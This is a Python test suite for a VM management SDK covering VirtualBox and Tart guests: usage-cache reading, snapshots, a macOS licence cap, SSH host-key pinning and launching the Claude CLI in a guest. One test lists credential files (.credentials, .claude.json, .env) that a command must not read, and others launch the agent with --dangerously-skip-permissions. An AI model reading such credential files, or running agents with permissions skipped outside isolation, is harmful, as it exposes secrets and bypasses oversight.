    """guest_usage_percent: the guest account's usage percentage
    from the usage cache the guest's own statusline writes, or "unknown" when the
    guest does not expose a fresh one. Never a guess, never a credential file."""

    def setUp(self):
        env = mock.patch.dict(os.environ, {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False)
        env.start()
        self.addCleanup(env.stop)
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
            self.vm = vmsdk.VM("ubuntu_new")

    @staticmethod
    def _cache(five=None, seven=None, age=5):
        import time
        d = {"primaries_refreshed_at": int(time.time()) - age}
        if five is not None:
            d["five_hour"] = {"utilization": five}
        if seven is not None:
            d["seven_day"] = {"utilization": seven}
        return json.dumps(d)

    def _usage(self, rc=0, out=""):
        with mock.patch.object(self.vm, "guest_exec", return_value=(rc, out)):
            return self.vm.guest_usage_percent()

    def test_returns_the_higher_of_the_two_windows(self):
        self.assertEqual(self._usage(0, self._cache(five=74, seven=81)), 81)
        self.assertEqual(self._usage(0, self._cache(five=92, seven=40)), 92)

    def test_one_window_is_enough(self):
        self.assertEqual(self._usage(0, self._cache(five=55)), 55)

    def test_unknown_when_the_login_exposes_no_cache(self):
        self.assertEqual(self._usage(1, "cat: /tmp/claude/statusline-usage-cache.json: No such file"), "unknown")

    def test_unknown_for_a_stale_cache(self):
        self.assertEqual(self._usage(0, self._cache(five=99, seven=99, age=100000)), "unknown")

    def test_unknown_without_a_refresh_stamp(self):
        self.assertEqual(self._usage(0, json.dumps({"five_hour": {"utilization": 10}})), "unknown")

    def test_unknown_for_junk(self):
        for out in ("", "not json", "[]", '{"five_hour": {"utilization": "high"}, "primaries_refreshed_at": 1}',
                    self._cache(five=True), self._cache(five=-3), self._cache(five=float("nan"))):
            with self.subTest(out=out):
                self.assertEqual(self._usage(0, out), "unknown")

    def test_an_over_limit_figure_is_kept_not_called_unknown(self):
        self.assertEqual(self._usage(0, self._cache(five=103, seven=40)), 103)
        self.assertEqual(self._usage(0, self._cache(five=100)), 100)

    def test_a_non_finite_figure_is_unknown(self):
        self.assertEqual(self._usage(0, self._cache(five=float("inf"))), "unknown")

    def test_unknown_when_the_guest_cannot_be_reached(self):
        with mock.patch.object(self.vm, "guest_exec", side_effect=vmsdk.VMError("not running")):
            self.assertEqual(self.vm.guest_usage_percent(), "unknown")

    def test_reads_only_the_usage_cache_file(self):
        with mock.patch.object(self.vm, "guest_exec", return_value=(0, self._cache(five=1))) as g:
            self.vm.guest_usage_percent()
        cmd = g.call_args[0][0]
        self.assertEqual(cmd, "cat " + vmsdk.GUEST_USAGE_CACHE)
        for secret in (".credentials", ".claude.json", ".env"):
            self.assertNotIn(secret, cmd)

    def test_cli_usage_prints_the_percent(self):
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "guest_usage_percent", return_value=81):
            with mock.patch("builtins.print") as p:
                rc = vmsdk.main(["ubuntu_new", "usage"])
        self.assertEqual(rc, 0)
        p.assert_called_once_with(81)

    def test_cli_usage_unreachable_vm_prints_unknown_exit_0(self):
        with mock.patch.object(vmsdk, "VM", side_effect=vmsdk.VMError("no such vm")):
            with mock.patch("builtins.print") as p:
                rc = vmsdk.main(["ubuntu_new", "usage"])
        self.assertEqual(rc, 0)
        p.assert_called_with("unknown")


def _ubuntu_up():
    import socket as _s
    try:
        with _s.create_connection(("127.0.0.1", 2222), timeout=3):
            return True
    except OSError:
        return False


@unittest.skipUnless(_ubuntu_up(), "ubuntu_new not reachable on 127.0.0.1:2222")
class TestLiveUbuntu(unittest.TestCase):
    def test_up_run_echo(self):
        vm = vmsdk.VM("ubuntu_new")
        banner = vm.up()
        self.assertIn("SSH-", banner)
        rc, out = vm.run("echo hi")
        self.assertEqual(rc, 0)
        self.assertIn("hi", out)
        vm.close()

    def test_baseline_restore_fast_path(self):
        import vbox as _vbox
        snap = "vmsdk_test_tmp"
        vm = vmsdk.VM("ubuntu_new")
        vm.up()
        if snap in vm.snapshots():
            _vbox._run("snapshot", "ubuntu_new", "delete", snap)
        vm.snapshot(snap)
        try:
            result = vm.baseline(snap)
            self.assertEqual(result, "restored")
        finally:
            rc, out = _vbox._run("snapshot", "ubuntu_new", "delete", snap)
            vm.close()
            self.assertEqual(rc, 0, f"snapshot cleanup failed: {out[-200:]}")


_TART_STUB = r"""#!/usr/bin/env bash
d="$TART_STUB_DIR"
printf '%s\n' "$*" >>"$d/calls.log"
case "$1" in
  list) printf '['; sep=
        for f in "$d"/vm.*; do [ -e "$f" ] || continue; n=${f##*/vm.}; case "$n" in *.run) continue;; esac
          r=false; [ -e "$f.run" ] && r=true; printf '%s{"Name":"%s","Running":%s,"Source":"local"}' "$sep" "$n" "$r"; sep=,
        done; printf ']\n' ;;
  get) [ -e "$d/vm.$2" ] && [ -e "$d/os.$2" ] || exit 1; printf '{"OS" : "%s", "Running" : false}\n' "$(cat "$d/os.$2")" ;;
  clone) [ -e "$d/vm.$2" ] || { echo "no such VM $2" >&2; exit 1; }; [ -e "$d/clone.delay" ] && sleep "$(cat "$d/clone.delay")"; cp "$d/vm.$2" "$d/vm.$3" ;;
  set) [ -e "$d/vm.$2" ] || exit 1; shift 2; echo "$*" >>"$d/sets.log" ;;
  run) n=${@: -1}; [ -e "$d/vm.$n" ] || exit 1; : >"$d/vm.$n.run" ;;
  stop) rm -f "$d/vm.$2.run" ;;
  delete) [ -e "$d/vm.$2.run" ] && exit 1; rm -f "$d/vm.$2" ;;
  ip) for i in 1 2 3 4 5 6 7 8 9 10; do [ -e "$d/vm.$2.run" ] && { echo 203.0.113.9; exit 0; }; sleep 0.2; done; exit 1 ;;
  *) exit 2 ;;
esac
"""


class TestTartVM(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        bindir = Path(self.tmp) / "bin"
        bindir.mkdir()
        stub = bindir / "tart"
        stub.write_text(_TART_STUB)
        stub.chmod(0o755)
        self.state = Path(self.tmp) / "state"
        self.state.mkdir()
        (self.state / "vm.tahoe-dev-base-v2").write_text("golden")
        env = mock.patch.dict(os.environ, {
            "PATH": f"{bindir}{os.pathsep}{os.environ['PATH']}", "TART_STUB_DIR": str(self.state),
            "HOME": self.tmp, "HIMMEL_TART_GUESTS": str(Path(self.tmp) / "none.json"),
            "HIMMEL_TART_PREFIX": "t-"})
        env.start()
        self.addCleanup(env.stop)
        def booted(vm, boot):
            for _ in range(50):
                if (self.state / f"vm.{vm.vm}.run").exists():
                    return "SSH-2.0-stub"
                time.sleep(0.1)
            raise AssertionError("tart run never started the stub VM")

        for target, kw in (("_wait_ssh", {"autospec": True, "side_effect": booted}),
                           ("_assert_image_clean", {})):
            m = mock.patch.object(vmsdk.TartVM, target, **kw)
            setattr(self, target, m.start())
            self.addCleanup(m.stop)
        self.vm = vmsdk.open_vm("mac_tahoe")

    def _calls(self):
        return (self.state / "calls.log").read_text().splitlines()

    def _running(self):
        return sorted(p.name[3:-4] for p in self.state.glob("vm.*.run"))

    def test_open_vm_routes_the_guest_to_tart_and_others_to_virtualbox(self):
        self.assertIsInstance(self.vm, vmsdk.TartVM)
        self.assertEqual((self.vm.os, self.vm.vm, self.vm.image), ("macos", "t-mac_tahoe", "tahoe-dev-base-v2"))
        with mock.patch.dict(os.environ, {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}), \
             mock.patch.object(vmsdk, "_load_dotenv_into_env"):
            self.assertNotIsInstance(vmsdk.open_vm("ubuntu_new"), vmsdk.TartVM)

    def test_guests_file_adds_a_linux_guest_and_shadows_a_vbox_name_only_on_darwin(self):
        f = Path(self.tmp) / "tart.json"
        f.write_text(json.dumps({"mac_linux": {"os": "ubuntu", "image": "u"},
                                 "ubuntu_new": {"os": "ubuntu", "image": "u"}}))
        with mock.patch.dict(os.environ, {"HIMMEL_TART_GUESTS": str(f)}):
            with mock.patch.object(vmsdk.platform, "system", return_value="Linux"):
                self.assertEqual(sorted(vmsdk._tart_guests()), ["mac_linux", "mac_tahoe"])
            with mock.patch.object(vmsdk.platform, "system", return_value="Darwin"):
                self.assertIn("ubuntu_new", vmsdk._tart_guests())

    def test_up_clones_the_golden_caps_resources_and_never_runs_it(self):
        self.assertEqual(self.vm.up(), "SSH-2.0-stub")
        self.assertEqual(self._running(), ["t-mac_tahoe"])
        calls = self._calls()
        self.assertIn("clone tahoe-dev-base-v2 t-mac_tahoe", calls)
        self.assertIn("--cpu 4 --memory 8192", (self.state / "sets.log").read_text())
        self.assertFalse(any("tahoe-dev-base-v2" in c and c.startswith(("run", "set", "stop", "delete"))
                             for c in calls))

    def test_up_refuses_a_third_macos_vm(self):
        for n in ("a", "b"):
            (self.state / f"vm.{n}").write_text("x")
            (self.state / f"vm.{n}.run").write_text("")
        with self.assertRaisesRegex(vmsdk.VMError, "licence"):
            self.vm.up()
        self.assertEqual(self._running(), ["a", "b"])

    def test_up_without_the_golden_says_how_to_build_it(self):
        (self.state / "vm.tahoe-dev-base-v2").unlink()
        with self.assertRaisesRegex(vmsdk.VMError, "golden image"):
            self.vm.up()

    def test_down_stops_and_reads_back(self):
        self.vm.up()
        self.vm.down()
        self.assertEqual(self._running(), [])

    def test_snapshot_scans_stops_clones_and_restarts(self):
        self.vm.up()
        self.vm.snapshot("clean")
        self._assert_image_clean.assert_called_once_with()
        self.assertEqual(self.vm.snapshots(), ["clean"])
        self.assertEqual(self._running(), ["t-mac_tahoe"])
        calls = self._calls()
        self.assertLess(calls.index("stop t-mac_tahoe --timeout 60"),
                        calls.index("clone t-mac_tahoe t-mac_tahoe--snap-clean"))

    def test_snapshot_of_a_stopped_guest_is_refused_unless_scan_skipped(self):
        self.vm.up()
        self.vm.down()
        with self.assertRaisesRegex(vmsdk.VMError, "not running"):
            self.vm.snapshot("clean")
        self.assertEqual(self.vm.snapshots(), [])
        with contextlib.redirect_stderr(io.StringIO()):
            self.vm.snapshot("clean", skip_secret_scan=True)
        self.assertEqual(self.vm.snapshots(), ["clean"])
        self.assertEqual(self._running(), [])

    def test_snapshot_never_replaces_an_existing_recovery_point(self):
        self.vm.up()
        self.vm.snapshot("clean")
        (self.state / "vm.t-mac_tahoe--snap-clean").write_text("keep")
        with self.assertRaisesRegex(vmsdk.VMError, "already exists"):
            self.vm.snapshot("clean")
        self.assertEqual((self.state / "vm.t-mac_tahoe--snap-clean").read_text(), "keep")
        self.assertEqual(self._running(), ["t-mac_tahoe"])

    def test_a_working_vm_that_is_the_golden_is_refused(self):
        with mock.patch.dict(os.environ, {"HIMMEL_TART_PREFIX": ""}), \
             mock.patch.dict(vmsdk._TART_GUESTS, {"tahoe-dev-base-v2": {"os": "macos", "image": "tahoe-dev-base-v2"}}):
            with self.assertRaisesRegex(vmsdk.VMError, "golden image"):
                vmsdk.open_vm("tahoe-dev-base-v2")

    def test_failed_cap_never_boots_the_guest_and_the_next_up_caps_again(self):
        real = vmsdk.TartVM._tart

        def failing_set(self, *args, **kw):
            if args[0] == "set":
                raise vmsdk.VMError("set failed")
            return real(self, *args, **kw)

        with mock.patch.object(vmsdk.TartVM, "_tart", failing_set):
            with self.assertRaisesRegex(vmsdk.VMError, "set failed"):
                self.vm.up()
        self.assertEqual(self._running(), [])
        self.vm.up()
        self.assertIn("--cpu 4 --memory 8192", (self.state / "sets.log").read_text())
        self.assertEqual(self._running(), ["t-mac_tahoe"])

    def test_snapshot_name_is_validated(self):
        self.vm.up()
        for bad in ("../x", "a b", "-x", ""):
            with self.assertRaises(vmsdk.VMError):
                self.vm.snapshot(bad)

    def test_restore_puts_the_snapshot_state_back_and_leaves_the_guest_stopped(self):
        self.vm.up()
        self.vm.snapshot("clean")
        (self.state / "vm.t-mac_tahoe").write_text("dirty")
        self.vm.restore("clean")
        self.assertEqual((self.state / "vm.t-mac_tahoe").read_text(), "golden")
        self.assertEqual(self._running(), [])
        self.assertEqual(self.vm.snapshots(), ["clean"])

    def test_restore_of_an_unknown_snapshot_changes_nothing(self):
        self.vm.up()
        with self.assertRaisesRegex(vmsdk.VMError, "no snapshot"):
            self.vm.restore("nope")
        self.assertEqual(self._running(), ["t-mac_tahoe"])

    def test_cli_cycle_with_revert_alias(self):
        for argv in (["up"], ["snapshot", "s1"], ["down"], ["revert", "s1"], ["down"]):
            with contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(vmsdk.main(["mac_tahoe", *argv]), 0, argv)
        self.assertEqual(self._running(), [])

    def test_provision_and_e2e_are_not_implemented_exit_4(self):
        for verb in ("provision", "e2e"):
            with contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(vmsdk.main(["mac_tahoe", verb]), 4)

    def test_sudo_runs_as_sudo_n(self):
        with mock.patch.object(vmsdk.VM, "run", return_value=(0, "")) as r:
            self.vm.run("id", sudo=True)
        r.assert_called_once_with("sudo -n bash -c id", sudo=False, timeout=300)

    def _put_running(self, name, os_name=None):
        (self.state / f"vm.{name}").write_text("x")
        (self.state / f"vm.{name}.run").write_text("")
        if os_name:
            (self.state / f"os.{name}").write_text(os_name)

    def test_concurrent_up_cannot_both_pass_the_macos_cap(self):
        self._put_running("m0", "darwin")
        (self.state / "clone.delay").write_text("0.6")
        vms = [vmsdk.TartVM(n, {"os": "macos", "image": "tahoe-dev-base-v2"}) for n in ("g1", "g2")]
        results = []

        def go(vm):
            try:
                vm.up()
                results.append("up")
            except vmsdk.VMError as e:
                results.append(str(e))

        ts = [threading.Thread(target=go, args=(v,)) for v in vms]
        for t in ts:
            t.start()
        for t in ts:
            t.join(60)
        self.assertEqual(sorted(r if r == "up" else "refused" for r in results),
                         ["refused", "up"], results)
        self.assertTrue(any("licence" in r for r in results if r != "up"))
        self.assertEqual(len(self._running()), 2)

    def test_admission_lock_times_out_with_a_clear_error_while_held(self):
        with vmsdk._tart_admission_lock():
            with self.assertRaisesRegex(vmsdk.VMError, "admission lock .* busy"):
                with vmsdk._tart_admission_lock(timeout=0.3):
                    pass
        with vmsdk._tart_admission_lock(timeout=0.3):
            pass

    def test_running_linux_guest_does_not_count_against_the_macos_cap(self):
        self._put_running("lin", "linux")
        self._put_running("mac1", "darwin")
        self.vm.up()
        self.assertEqual(self._running(), ["lin", "mac1", "t-mac_tahoe"])

    def test_two_known_macos_still_refuse_even_beside_a_linux_guest(self):
        self._put_running("lin", "linux")
        self._put_running("mac1", "darwin")
        self._put_running("mac2", "darwin")
        with self.assertRaisesRegex(vmsdk.VMError, "licence"):
            self.vm.up()
        self.assertEqual(self._running(), ["lin", "mac1", "mac2"])

    def test_unknown_guest_os_is_counted_conservatively(self):
        self._put_running("lin", "linux")
        self._put_running("mystery1")
        self._put_running("mystery2")
        with self.assertRaisesRegex(vmsdk.VMError, "licence"):
            self.vm.up()
        self.assertEqual(self._running(), ["lin", "mystery1", "mystery2"])

    def test_one_unknown_plus_a_linux_guest_still_allows_a_macos_guest(self):
        self._put_running("lin", "linux")
        self._put_running("mystery")
        self.vm.up()
        self.assertIn("t-mac_tahoe", self._running())

    def test_a_linux_tart_guest_itself_is_never_capped(self):
        self._put_running("m1", "darwin")
        self._put_running("m2", "darwin")
        lin = vmsdk.TartVM("lin_guest", {"os": "ubuntu", "image": "tahoe-dev-base-v2"})
        lin.up()
        self.assertIn(lin.vm, self._running())

    @staticmethod
    def _keys():
        import paramiko
        return paramiko.RSAKey.generate(2048), paramiko.RSAKey.generate(2048)

    def _connect_with(self, key, vm=None):
        """Drive TartVM.ssh() with a fake paramiko client presenting `key` as the host key."""
        import paramiko

        class _FakeClient:
            def set_missing_host_key_policy(self, p):
                self.policy = p

            def connect(self, hostname, **kw):
                self.policy.missing_host_key(self, hostname, key)

            def close(self):
                pass

        vm = vm or self.vm
        with mock.patch.object(paramiko, "SSHClient", _FakeClient), \
             mock.patch.object(vmsdk.TartVM, "_ip", return_value="203.0.113.9"):
            vm._client = None
            return vm.ssh()

    def test_first_connect_pins_the_host_key_and_later_connects_must_match(self):
        k1, k2 = self._keys()
        self._connect_with(k1)
        kh = self.vm._known_hosts_file()
        self.assertEqual(kh.stat().st_mode & 0o777, 0o600)
        self.assertIn(self.vm.vm, kh.read_text())
        self._connect_with(k1)
        self.vm._client = None
        with self.assertRaisesRegex(vmsdk.VMError, "host key MISMATCH"):
            self._connect_with(k2)
        self.assertIsNone(self.vm._client)
        self.assertNotIn("203.0.113", kh.read_text())

    def test_restore_clears_the_pin_so_the_regenerated_key_is_repinned(self):
        k1, k2 = self._keys()
        self.vm.up()
        self._connect_with(k1)
        self.vm.snapshot("clean")
        self.vm.restore("clean")
        self.assertFalse(self.vm._known_hosts_file().exists())
        self._connect_with(k2)
        self._connect_with(k2)
        with self.assertRaisesRegex(vmsdk.VMError, "host key MISMATCH"):
            self._connect_with(k1)

    def test_a_freshly_cloned_guest_drops_a_stale_pin(self):
        k1, k2 = self._keys()
        self._connect_with(k1)
        self.assertTrue(self.vm._known_hosts_file().exists())
        self.vm.up()
        self.assertFalse(self.vm._known_hosts_file().exists())
        self._connect_with(k2)

    def test_pinned_key_of_another_type_is_refused(self):
        import paramiko
        k1, _ = self._keys()
        self._connect_with(k1)
        with self.assertRaisesRegex(vmsdk.VMError, "host key MISMATCH"):
            self._connect_with(paramiko.ECDSAKey.generate())

    def test_a_start_that_never_lists_as_running_fails_and_is_killed(self):
        proc = mock.Mock(**{"poll.return_value": None})
        with mock.patch.object(vmsdk.TartVM, "_running", return_value=False):
            self.vm._proc = proc
            with self.assertRaisesRegex(vmsdk.VMError, "not listed as running"):
                self.vm._await_running(limit=0.2)
        proc.kill.assert_called_once_with()

    def test_a_run_that_exits_just_after_the_guest_is_marked_running_succeeds(self):
        proc = mock.Mock(returncode=0, **{"poll.return_value": 0})
        with mock.patch.object(vmsdk.TartVM, "_running", side_effect=[False, True]):
            self.vm._proc = proc
            self.vm._await_running(limit=5)
        proc.kill.assert_not_called()

    def test_a_run_that_exits_while_the_guest_does_not_run_fails(self):
        proc = mock.Mock(returncode=1, **{"poll.return_value": 1})
        with mock.patch.object(vmsdk.TartVM, "_running", return_value=False):
            self.vm._proc = proc
            with self.assertRaisesRegex(vmsdk.VMError, "exited rc 1 before it was running"):
                self.vm._await_running(limit=5)

    def test_a_failed_status_read_stops_the_started_guest(self):
        proc = mock.Mock(**{"poll.return_value": None})
        with mock.patch.object(vmsdk.TartVM, "_running", side_effect=vmsdk.VMError("tart list broke")):
            self.vm._proc = proc
            with self.assertRaisesRegex(vmsdk.VMError, "tart list broke"):
                self.vm._await_running(limit=5)
        proc.kill.assert_called_once_with()

    def test_two_first_connects_at_once_cannot_both_pin(self):
        import paramiko
        k1, k2 = self._keys()
        policy = vmsdk._PinnedHostKeyPolicy(self.vm._known_hosts_file(), self.vm.vm)
        save, errors, second = paramiko.HostKeys.save, [], []

        def other():
            try:
                policy.missing_host_key(None, "h", k2)
            except vmsdk.VMError as e:
                errors.append(str(e))

        def save_with_a_second_connect(keys, path):
            if not second:
                second.append(threading.Thread(target=other))
                second[0].start()
                second[0].join(1)
            save(keys, path)

        with mock.patch.object(paramiko.HostKeys, "save", save_with_a_second_connect):
            policy.missing_host_key(None, "h", k1)
            second[0].join(30)
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("MISMATCH", errors[0])

    def test_missing_tart_is_a_clear_error(self):
        with mock.patch.dict(os.environ, {"PATH": "/nonexistent"}), \
             mock.patch.object(vmsdk.os, "access", return_value=False):
            with self.assertRaisesRegex(vmsdk.VMError, "tart not found") as cm:
                self.vm.up()
        hint = str(cm.exception)
        self.assertIn("brew trust --formula openai/tools/softnet", hint)
        self.assertIn("brew install openai/tools/tart", hint)
        self.assertNotIn("cirruslabs", hint)


class TestDriveClaudeMacGuest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.vm = vmsdk.TartVM("mac_tahoe", {"os": "macos", "image": "golden"})
        self.bin = Path(self.tmp) / "bin"
        self.bin.mkdir()

    def _exe(self, path, body):
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("#!/bin/sh\n" + body + "\n")
        path.chmod(0o755)
        return path

    def _drive(self, claude_path, cwd, timeout=600):
        calls = []

        def fake_run(cmd, **kw):
            calls.append(cmd)
            if "command -v claude" in cmd:
                return 0, claude_path + "\n"
            if cmd.endswith("&& pwd"):
                return 0, cwd + "\n"
            return 0, ""

        with mock.patch.object(self.vm, "run", side_effect=fake_run):
            self.vm.drive_claude("hello", cwd=cwd, timeout=timeout)
        return calls

    def _sh(self, cmd):
        env = {"HOME": self.tmp, "PATH": f"{self.bin}{os.pathsep}/usr/bin{os.pathsep}/bin"}
        return subprocess.run(["sh", "-c", cmd], env=env, capture_output=True, text=True, timeout=30)

    def test_probes_with_the_zsh_login_shell_and_never_bash(self):
        calls = self._drive("/opt/homebrew/bin/claude", self.tmp)
        self.assertIn("zsh -lc 'command -v claude'", calls[0])
        self.assertFalse(any("bash -lc" in c for c in calls), calls)

    def test_probe_falls_back_to_the_known_install_paths(self):
        self._exe(self.bin / "zsh", "exit 1")
        claude = self._exe(Path(self.tmp) / ".local/bin/claude", "exit 0")
        r = self._sh(self._drive(str(claude), self.tmp)[0])
        self.assertEqual((r.returncode, r.stdout.strip()), (0, str(claude)))

    def test_profile_noise_is_dropped_from_the_probed_path(self):
        calls = self._drive("welcome back\n/opt/homebrew/bin/claude", self.tmp)
        self.assertIn("&& /opt/homebrew/bin/claude hello", calls[-1])
        self.assertNotIn("welcome back", calls[-1])

    def test_logout_noise_after_the_probed_path_is_dropped(self):
        calls = self._drive("/opt/homebrew/bin/claude\nbye", self.tmp)
        self.assertIn("&& /opt/homebrew/bin/claude hello", calls[-1])

    def test_launch_needs_no_timeout_binary_and_keeps_the_exit_status(self):
        self._exe(self.bin / "zsh", 'exec /bin/sh -c "$2"')
        claude = self._exe(Path(self.tmp) / "claude", 'echo "ran $*"; exit 3')
        launch = self._drive(str(claude), self.tmp)[-1]
        self.assertFalse(launch.startswith("timeout "), launch)
        r = self._sh(launch)
        self.assertEqual(r.returncode, 3, r.stderr)
        self.assertIn("ran hello --dangerously-skip-permissions", r.stdout)

    def test_launch_kills_the_whole_session_at_the_timeout(self):
        self._exe(self.bin / "zsh", 'exec /bin/sh -c "$2"')
        claude = self._exe(Path(self.tmp) / "claude", "sleep 20")
        started = time.monotonic()
        r = self._sh(self._drive(str(claude), self.tmp, timeout=1)[-1])
        self.assertEqual(r.returncode, 124, r.stderr)
        self.assertLess(time.monotonic() - started, 10)


class TestVboxPowerOffAborted(unittest.TestCase):
    def test_an_aborted_vm_is_already_off(self):
        import vbox as _vbox
        with mock.patch.object(_vbox, "state", return_value="aborted"), \
             mock.patch.object(_vbox, "_run", return_value=(1, "not currently running")) as run:
            _vbox.power_off("vm", graceful=False)
        run.assert_not_called()


if __name__ == "__main__":
    unittest.main()
